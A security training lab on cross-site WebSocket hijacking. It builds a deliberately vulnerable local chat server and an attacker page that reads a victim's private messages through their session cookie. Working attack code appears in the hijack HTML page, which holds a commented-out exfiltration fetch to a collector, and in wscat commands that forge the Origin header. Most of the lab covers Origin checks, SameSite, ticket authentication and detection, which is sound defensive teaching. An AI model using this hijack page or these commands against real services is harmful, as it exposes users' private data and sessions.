# Lab: WebSocket Hijacking

Read a logged-in user's private chat history from an attacker-controlled origin by opening a WebSocket their browser authenticates for you — then measure which of `Origin` validation and `SameSite` actually stops it, and which merely stops a browser.

> [!warning] Authorized use only
> Run this only against the disposable targets written below, on an isolated host, bound to
> `127.0.0.1`, in a throwaway browser profile with no sessions to anything you care about.
> Cross-site WebSocket hijacking reads another person's live data out of their session; against any
> system you do not own that is unauthorised access, and a long-lived socket makes it a continuing
> one.

**Module:** Client-Side Attacks · **Target:** self-hosted Python WebSocket server plus a static attacker origin (both written below) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A01:2021

---

## Objective

Prove a complete cross-site WebSocket hijacking (CSWSH) chain and be able to say precisely what each defence does and does not cover. By the end you will have:

1. Stood up a WebSocket service that authenticates from the session cookie and never checks `Origin`.
2. Hijacked it from a **command-line client** with a forged `Origin`, proving `Origin` is not authentication.
3. Hijacked it from a **real browser** on an unrelated origin, with no forgery at all, and captured the victim's private messages.
4. Shown that `SameSite=Lax` stops the browser attack — and understood the mechanism, which is different from why it failed in [[Lab-XS-Leaks-Frame-Counting]].
5. Added an `Origin` allow-list and shown the browser attack close with code `1008`.
6. Shown the same allow-list being defeated by the command-line client, and understood why that is still the correct defence for this threat.
7. Named the control that fixes the underlying problem rather than the delivery mechanism.

Browser results were captured in **Chrome 151** driven by Playwright; command-line results with **wscat 6.1.0** and **Python `websockets` 16.0** on **Python 3.13.14**. Re-measure on the engines and library versions your target uses.

## Prerequisites

Knowledge:

- The WebSocket handshake is an ordinary HTTP `GET` with `Upgrade: websocket`, and the browser attaches cookies to it exactly as it would to any other subresource request. If that sentence is not obvious yet, read the RFC section listed under [References](#references) before starting.
- Why the Same-Origin Policy does not apply to WebSockets the way it applies to `fetch` — there is no preflight, no CORS response header to satisfy, and no read-blocking. The server's `Origin` check is the *only* origin control in the protocol.
- CSRF fundamentals, because CSWSH is CSRF with a readable response — [[Cross-site-Request-Forgery-(CSRF-XSRF)]] and [[SameSite-Cookie-Bypass]].

Tooling:

- `python3` with the `websockets` library (**16.0** here) and Flask for the cookie-issuing origin.
- `wscat` (**6.1.0** here) for the command-line client, plus `script` to give it a pty — see the note in step 2.
- A Chromium-based browser in a throwaway profile.

> [!note] Why there are two clients
> `wscat` shows you what an attacker who is *not* a browser can do — forge any header, including
> `Origin`. The browser shows you what an attacker who *is* a browser can do — nothing forged, but
> the victim's cookies attached automatically. The two threat models need different defences, and
> conflating them is the most common mistake in this area.

## Environment Setup

### 1. Check the ports

```bash
ss -ltn | grep -E ':(5005|5006|8765|8766)\b' || echo 'all free'
```

### 2. Write the WebSocket service

```bash
mkdir -p ~/labs/cswsh && cd ~/labs/cswsh
```

Save as `chat_ws.py`:

```python
#!/usr/bin/env python3
"""Deliberately vulnerable chat WebSocket: authenticates with the session cookie
and never validates the Origin header."""
import asyncio, json
from http.cookies import SimpleCookie
from websockets.asyncio.server import serve

SESSIONS = {"sess-carlos-9f83": "carlos"}
HISTORY = {
    "carlos": [
        {"from": "billing", "text": "Your card ending 4242 was charged GBP 240.00"},
        {"from": "support", "text": "Password reset code for carlos is 481902"},
    ]
}

def user_from(headers):
    c = SimpleCookie()
    c.load(headers.get("Cookie", ""))
    sid = c["session"].value if "session" in c else None
    return SESSIONS.get(sid)

async def handler(ws):
    user = user_from(ws.request.headers)
    origin = ws.request.headers.get("Origin", "<none>")
    print(f"[ws] connection origin={origin} user={user}")
    if not user:
        await ws.send(json.dumps({"error": "unauthenticated"}))
        return
    async for raw in ws:
        if raw.strip() == "READY":
            await ws.send(json.dumps({"user": user, "history": HISTORY[user]}))
        else:
            await ws.send(json.dumps({"echo": raw}))

async def main():
    async with serve(handler, "127.0.0.1", 8765):
        print("ws://127.0.0.1:8765/ up")
        await asyncio.Future()

asyncio.run(main())
```

The vulnerability is entirely in what is missing: `handler` reads the cookie and never looks at `origin` except to print it.

### 3. Reuse the cookie-issuing origin

This lab shares its HTTP origin with [[Lab-XS-Leaks-Frame-Counting]] — `target.py` on port 5005, which provides `/login` (`SameSite=None; Secure`), `/login-lax` and `/login-strict`. Build it from that lab if you have not already; the only thing needed here is a route that sets `session=sess-carlos-9f83` on host `127.0.0.1`.

> [!important] Cookies ignore ports
> The cookie is set by `http://127.0.0.1:5005` and is sent to `ws://127.0.0.1:8765` because cookie
> scope is `(host, path)` and does **not** include the port. That is not a quirk of this lab; it is
> why a WebSocket service on a different port from the web application is still inside the same
> cookie boundary, and why "the socket is on a separate service" is not an isolation argument.

### 4. Write the attacker page

Save as `evil/cswsh.html`, served from the attacker origin on port 5006:

```html
<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Free Kitten Pictures</title></head>
<body><h1>Free Kitten Pictures</h1><pre id="out">connecting...</pre>
<script>
const out = document.getElementById('out');
const ws = new WebSocket('ws://127.0.0.1:8765/');
ws.onopen    = () => { out.textContent = 'OPEN (handshake accepted)\n'; ws.send('READY'); };
ws.onmessage = e => {
  out.textContent += 'STOLEN: ' + e.data + '\n';
  // A real exploit would post this to the attacker's collector:
  // fetch('http://localhost:5006/collect', {method:'POST', body:e.data, mode:'no-cors'});
};
ws.onerror   = () => { out.textContent += 'ERROR (handshake rejected)\n'; };
ws.onclose   = e => { out.textContent += 'CLOSED code=' + e.code + '\n'; };
</script></body></html>
```

Note there is no user gesture, no form, no token and no click. The socket opens on page load.

### 5. Start everything

```bash
python3 chat_ws.py &
python3 target.py &                      # from the XS-Leaks lab, port 5005
( cd evil && python3 -m http.server 5006 --bind 127.0.0.1 & )
ss -ltn | grep 8765
```

```text
LISTEN 0      100        127.0.0.1:8765       0.0.0.0:*
```

---

## Walkthrough

### Step 1 — Look at the handshake

A WebSocket connection begins life as this, and nothing more:

```http
GET / HTTP/1.1
Host: 127.0.0.1:8765
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: http://localhost:5006
Cookie: session=sess-carlos-9f83
```

Three properties of that request are the entire attack surface:

- **The browser attached `Cookie` automatically**, because the handshake is an ordinary credentialed request to `127.0.0.1`.
- **The browser set `Origin` honestly**, and page script cannot change it — `WebSocket` exposes no header API.
- **There is no CORS negotiation.** With `fetch`, a cross-origin response is *withheld from the caller* unless the server opts in. With WebSockets there is no such gate: if the handshake completes, the attacker's script reads every frame. `Sec-WebSocket-Key` is a cache-poisoning and proxy-confusion guard, not an authorisation token.

So the server's decision to accept or reject based on `Origin` is the only origin control that exists, and this server does not make it.

### Step 2 — Hijack from the command line

`wscat` lets you set any header, including the two that matter:

```bash
wscat --no-color -c ws://127.0.0.1:8765/ \
      -H 'Cookie: session=sess-carlos-9f83' \
      -o http://evil.example -x READY -w 3
```

```json
{"user": "carlos", "history": [{"from": "billing", "text": "Your card ending 4242 was charged GBP 240.00"}, {"from": "support", "text": "Password reset code for carlos is 481902"}]}
```

> [!note] wscat needs a terminal
> Run non-interactively — piping stdin from `/dev/null` or a here-string — `wscat` 6.1.0 exits
> before completing the handshake and the server logs
> `EOFError: connection closed while reading HTTP request line`. Wrap it in a pty:
> `script -qec "wscat …" /dev/null`. This is a tooling quirk, not a target behaviour; if you see
> that server-side traceback, fix the pty before you conclude anything about the target.

What this proves and what it does not: it proves the service authenticates purely on the cookie and that a stolen or borrowed cookie is game over. It does **not** prove CSWSH, because you supplied the cookie yourself. Keep the two separate in a report — this is a *stolen credential* scenario, and its `Origin` header is worthless as evidence because you typed it.

### Step 3 — Hijack from a browser, with nothing forged

In the throwaway profile, visit `http://127.0.0.1:5005/login` to become carlos, then visit the attacker page at `http://localhost:5006/cswsh.html`. Captured:

```text
OPEN (handshake accepted)
STOLEN: {"user": "carlos", "history": [{"from": "billing", "text": "Your card ending 4242 was charged GBP 240.00"}, {"from": "support", "text": "Password reset code for carlos is 481902"}]}
```

This is the real finding. An unrelated origin, with no XSS on the target, no CSRF token to defeat and no user interaction beyond loading a page, read the victim's billing history and a live password-reset code out of their authenticated session.

Two things make it worse than classic CSRF:

- **It is bidirectional.** Classic CSRF is write-only: the attacker fires a request and cannot read the answer. Here the attacker reads every frame the server sends — the *response* is the payload.
- **It persists.** The socket stays open. Every message the server pushes to that user for as long as the tab lives goes to the attacker too, including messages generated by the victim's activity in another tab.

### Step 4 — Test `SameSite=Lax`

Visit `http://127.0.0.1:5005/login-lax` to reissue the cookie as `SameSite=Lax`, then reload the attacker page. Captured:

```text
OPEN (handshake accepted)
STOLEN: {"error": "unauthenticated"}
CLOSED code=1000
```

The handshake still succeeded — the server has no `Origin` check, so it accepts anyone — but the cookie was **not sent**, so the server saw no session and answered `unauthenticated`.

The mechanism is worth contrasting with the XS-Leaks lab, where `Lax` made no difference at all. `SameSite=Lax` permits cookies on top-level navigations with a safe method; a WebSocket handshake initiated by page script is a **subresource-style request**, not a navigation, so the carve-out does not apply and the cookie is withheld. Same attribute, opposite outcome, because the request type differs. That is the whole reason to test both rather than reasoning from a slogan.

Because `Lax` is the modern default for cookies with no explicit `SameSite`, many real applications are accidentally protected against CSWSH. "Accidentally" is doing a lot of work in that sentence: an application that sets `SameSite=None` for a legitimate third-party embed, or that authenticates the socket from a token in the URL rather than a cookie, loses the protection instantly and silently.

### Step 5 — Add the `Origin` allow-list

The protocol-level fix. Copy the server to `chat_ws_fixed.py`, listen on 8766, and add three lines:

```python
ALLOWED = {"http://127.0.0.1:5005"}

async def handler(ws):
    user = user_from(ws.request.headers)
    origin = ws.request.headers.get("Origin", "<none>")
    print(f"[ws] connection origin={origin} user={user}")
    if ws.request.headers.get("Origin") not in ALLOWED:
        await ws.close(code=1008, reason="origin not allowed")
        return
    if not user:
        await ws.send(json.dumps({"error": "unauthenticated"}))
        return
    ...
```

Reissue the `SameSite=None` cookie via `/login` so that the cookie policy is *not* the thing under test, point the attacker page at port 8766, and reload. Captured:

```text
OPEN (handshake accepted)
CLOSED code=1008
```

No data. `1008` is the policy-violation close code, and because page script cannot set `Origin`, a browser-based attacker has no way around it.

Note the check is `not in ALLOWED` — an exact set membership test. The failure modes to avoid are exactly the ones from CORS review: `origin.startswith("https://good.com")` matches `https://good.com.evil.net`; `"good.com" in origin` matches `https://evil.com/?x=good.com`; and treating a missing `Origin` as acceptable re-opens the door for every non-browser client. Reject `<none>` explicitly unless you have a documented reason not to.

### Step 6 — Defeat the allow-list from the command line, and interpret it correctly

```bash
wscat --no-color -c ws://127.0.0.1:8766/ \
      -H 'Cookie: session=sess-carlos-9f83' \
      -o http://127.0.0.1:5005 -x READY -w 3
```

```json
{"user": "carlos", "history": [{"from": "billing", "text": "Your card ending 4242 was charged GBP 240.00"}, {"from": "support", "text": "Password reset code for carlos is 481902"}]}
```

The allow-list is bypassed trivially, because `Origin` is a header and a non-browser client owns every header it sends.

Do not conclude that `Origin` validation is worthless. Conclude what is actually true: **`Origin` is a defence against the browser, not a defence against an attacker with a terminal.** CSWSH is precisely a browser-mediated attack — the attacker's whole capability is "make the victim's browser do something" — so validating `Origin` removes it completely. What `Origin` validation cannot do is authenticate a client, which is why it must sit alongside, never instead of, a real credential.

Write both sentences in your report. A finding that says "Origin can be spoofed with curl, so the fix is inadequate" will be closed as invalid, and it deserves to be.

### Step 7 — The control that actually fixes the class

Both defences so far are about the *handshake*. The durable fix is to stop the handshake from being sufficient:

```javascript
// Client, on the application's own origin: obtain a short-lived, single-use
// ticket over an authenticated XHR that CORS already protects, then present it.
const { ticket } = await (await fetch('/api/ws-ticket', {credentials: 'same-origin'})).json();
const ws = new WebSocket('wss://app.example/socket');
ws.onopen = () => ws.send(JSON.stringify({ type: 'auth', ticket }));
```

The server refuses to emit any data until it receives a valid, unexpired, single-use ticket bound to that session. An attacker's page cannot obtain the ticket, because the ticket endpoint is an ordinary XHR governed by CORS and the Same-Origin Policy — the exact protection WebSockets lack.

The ticket goes in the **first frame**, not in the URL. A token in the WebSocket URL ends up in proxy logs, browser history and `Referer`-adjacent telemetry, which trades a hijacking bug for a credential-disclosure one.

---

## Expected Result

> [!success] Proof of exploitation
> A page served from `http://localhost:5006` opened `ws://127.0.0.1:8765/` with no user interaction
> and received **`{"user": "carlos", "history": [… "Your card ending 4242 was charged GBP 240.00" …
> "Password reset code for carlos is 481902"]}`** — the victim's private messages, read from an
> unrelated origin in Chrome 151, with nothing forged. Reissuing the session cookie as
> `SameSite=Lax` reduced the same attack to `{"error": "unauthenticated"}`; adding an exact `Origin`
> allow-list closed the connection with **code 1008** and no data, while `wscat` 6.1.0 with a forged
> `Origin: http://127.0.0.1:5005` still retrieved the full history — demonstrating that `Origin`
> validation defeats the browser-borne attack and does not authenticate a client.

## Detection

Better than XS-Leaks, worse than a padding oracle. The handshake is a real HTTP request and therefore loggable — if your logging covers upgrade requests at all, which is the first thing to check.

| Source | Signal |
| --- | --- |
| WebSocket / reverse-proxy handshake log | An `Origin` header that is not one of the application's own origins, on a connection that authenticated successfully. **This is the definitive signal**, and it is free once you log the header. |
| Handshake log | A **missing** `Origin` on a connection carrying a session cookie. Browsers always send it; its absence means a non-browser client is using a browser's credential. |
| Handshake log | `Sec-Fetch-Site: cross-site` on the upgrade request — see [[Fetch-Metadata-Headers]]. |
| Application session telemetry | Two concurrent sockets for one session from different `Origin` values, or from different IPs — the victim's own tab plus the attacker's. |
| Message-rate metrics | A socket that sends `READY`-equivalent commands immediately on open and then never interacts, unlike a human client. |

What a defender will **not** see: anything after the handshake, if the socket carries no distinguishing traffic. The attacker can simply listen. Nor does a WAF help — the handshake is a well-formed `GET` with no payload.

Two practical instrumentation notes. Many reverse proxies log the upgrade request as a normal request and then stop, so the connection's *lifetime* and byte counts are invisible; add them deliberately. And `Origin` is frequently not in the default access-log format — adding it is a one-line change with a very high detection return here.

## Remediation

**1. Validate `Origin` on the handshake, with exact matching, rejecting absent values.**

```python
ALLOWED = {"https://app.example"}          # exact, scheme+host+port

if ws.request.headers.get("Origin") not in ALLOWED:
    await ws.close(code=1008, reason="origin not allowed")
    return
```

Verified above to close the browser attack with `1008`. Never build this from `startswith`, `in`, or a regular expression assembled from a configured domain.

**2. Authenticate the socket with a ticket, not with the ambient cookie.** Section 7 above. This is the fix that removes the class rather than the delivery route, because it makes the handshake insufficient by construction.

**3. Set `SameSite` on the session cookie deliberately.** `Lax` is enough to stop CSWSH and was verified to do so; `Strict` is stronger and breaks inbound links. The important word is *deliberately* — record the decision, and add a test that fails if the attribute is ever dropped, because a change from `Lax` to `None` for an unrelated embedding requirement silently re-opens this.

**4. Re-authorise per message, not just per connection.** A long-lived socket outlives logout, password change and role revocation unless something re-checks. Bind the connection to the session and terminate it when the session ends — see [[Logout-and-Session-Timeout-Testing]] and [[Concurrent-Session-Handling]].

**5. Use `wss://` exclusively.** Everything above is moot against a network attacker if the socket is plaintext. `ws://` is used in this lab only because both ends are on loopback.

Defence in depth, in priority order:

1. Ticket-based authentication in the first frame — removes the class.
2. Exact `Origin` allow-list on the handshake — removes the browser-borne attack.
3. `SameSite=Lax` or `Strict` on the session cookie — removes the credential from the cross-site handshake.
4. Session-bound socket lifetime with per-message authorisation — bounds the damage.
5. `Origin` and `Sec-Fetch-Site` in the handshake log, with alerting on foreign values — makes attempts visible.

The tempting-but-wrong fixes, both seen often: putting a CSRF token in the WebSocket **URL** (it leaks into logs, history and proxies, and it is replayable), and relying on `Sec-WebSocket-Key` for anything security-relevant (it is a fixed-transform handshake guard, computed by the client, and provides no authentication whatsoever).

## Cleanup

```bash
pkill -f 'python3 chat_ws.py'
pkill -f 'python3 chat_ws_fixed.py'
pkill -f 'python3 target.py'
pkill -f 'http.server 5006'
rm -rf ~/labs/cswsh
rm -rf /tmp/xsleak-profile          # the throwaway browser profile and its cookies
```

Close the attacker tab explicitly. An open tab holds an open socket, and a lab that leaves a live authenticated connection running is the exact condition the lab is about.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `wscat` prints nothing and the server logs `EOFError: connection closed while reading HTTP request line` | `wscat` 6.1.0 exited before the handshake because stdin was not a terminal. | Wrap it: `script -qec "wscat …" /dev/null`. |
| Browser shows `ERROR (handshake rejected)` immediately | The server is not listening, or the port in the page does not match. | `ss -ltn \| grep 876`, and check the URL in `cswsh.html`. |
| `STOLEN: {"error": "unauthenticated"}` when you expected data | The cookie was not sent — usually `SameSite=Lax`/`Strict` still in effect from a later step. | Re-visit `/login` (the `SameSite=None` route) and reload the attacker page. |
| Chrome refuses the `Secure` cookie | The host is no longer loopback. | `127.0.0.1` and `localhost` are trustworthy origins; anything else needs real HTTPS. |
| Mixed-content error opening `ws://` | The attacker page is served over HTTPS. | Serve the attacker page over plain HTTP for this lab, or move both ends to TLS. |
| `websockets` raises `AttributeError` on `ws.request` | Older library version with the legacy API. | This lab targets `websockets` 16.0's `websockets.asyncio.server`; check `python3 -c "import websockets; print(websockets.__version__)"`. |
| Connection closes with `1008` when you did not expect it | You are pointed at the fixed server on 8766. | Use 8765 for the vulnerable one. |

## References

- RFC 6455, The WebSocket Protocol (IETF) — §1.3 opening handshake, §10.2 origin considerations: <https://www.rfc-editor.org/rfc/rfc6455>
- MDN — The WebSocket API: <https://developer.mozilla.org/en-US/docs/Web/API/WebSockets_API>
- MDN — Writing WebSocket servers, including `Origin` handling: <https://developer.mozilla.org/en-US/docs/Web/API/WebSockets_API/Writing_WebSocket_servers>
- MDN — `CloseEvent.code` values, including 1008: <https://developer.mozilla.org/en-US/docs/Web/API/CloseEvent/code>
- OWASP Web Security Testing Guide — Testing WebSockets (WSTG-CLNT-10): <https://owasp.org/www-project-web-security-testing-guide/>
- PortSwigger Web Security Academy — Cross-site WebSocket hijacking: <https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking>
- CWE-1385: Missing Origin Validation in WebSockets: <https://cwe.mitre.org/data/definitions/1385.html>
- Python `websockets` documentation: <https://websockets.readthedocs.io/>
- wscat / `ws` project documentation: <https://github.com/websockets/wscat>

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the parent class; CSWSH is CSRF where the attacker can also read the reply.
- [[SameSite-Cookie-Bypass]] — why `Lax` stopped this attack but not the one in the XS-Leaks lab.
- [[Cookie-Attributes]] — the attribute reference behind step 4.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the negotiation WebSockets do not have, and the exact-matching discipline the allow-list borrows.
- [[Fetch-Metadata-Headers]] — `Sec-Fetch-Site` on the upgrade request, for detection and for isolation.
- [[Lab-XS-Leaks-Frame-Counting]] — the sibling lab that shares this cookie-issuing origin and reaches the opposite `SameSite` result.
- [[Concurrent-Session-Handling]] — the session-lifetime questions a long-lived socket raises.
- [[Logout-and-Session-Timeout-Testing]] — whether the socket dies when the session does.
- [[Protocol-Level-Assessment]] — the capstone that assesses upgrade and streaming protocols across a whole application.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
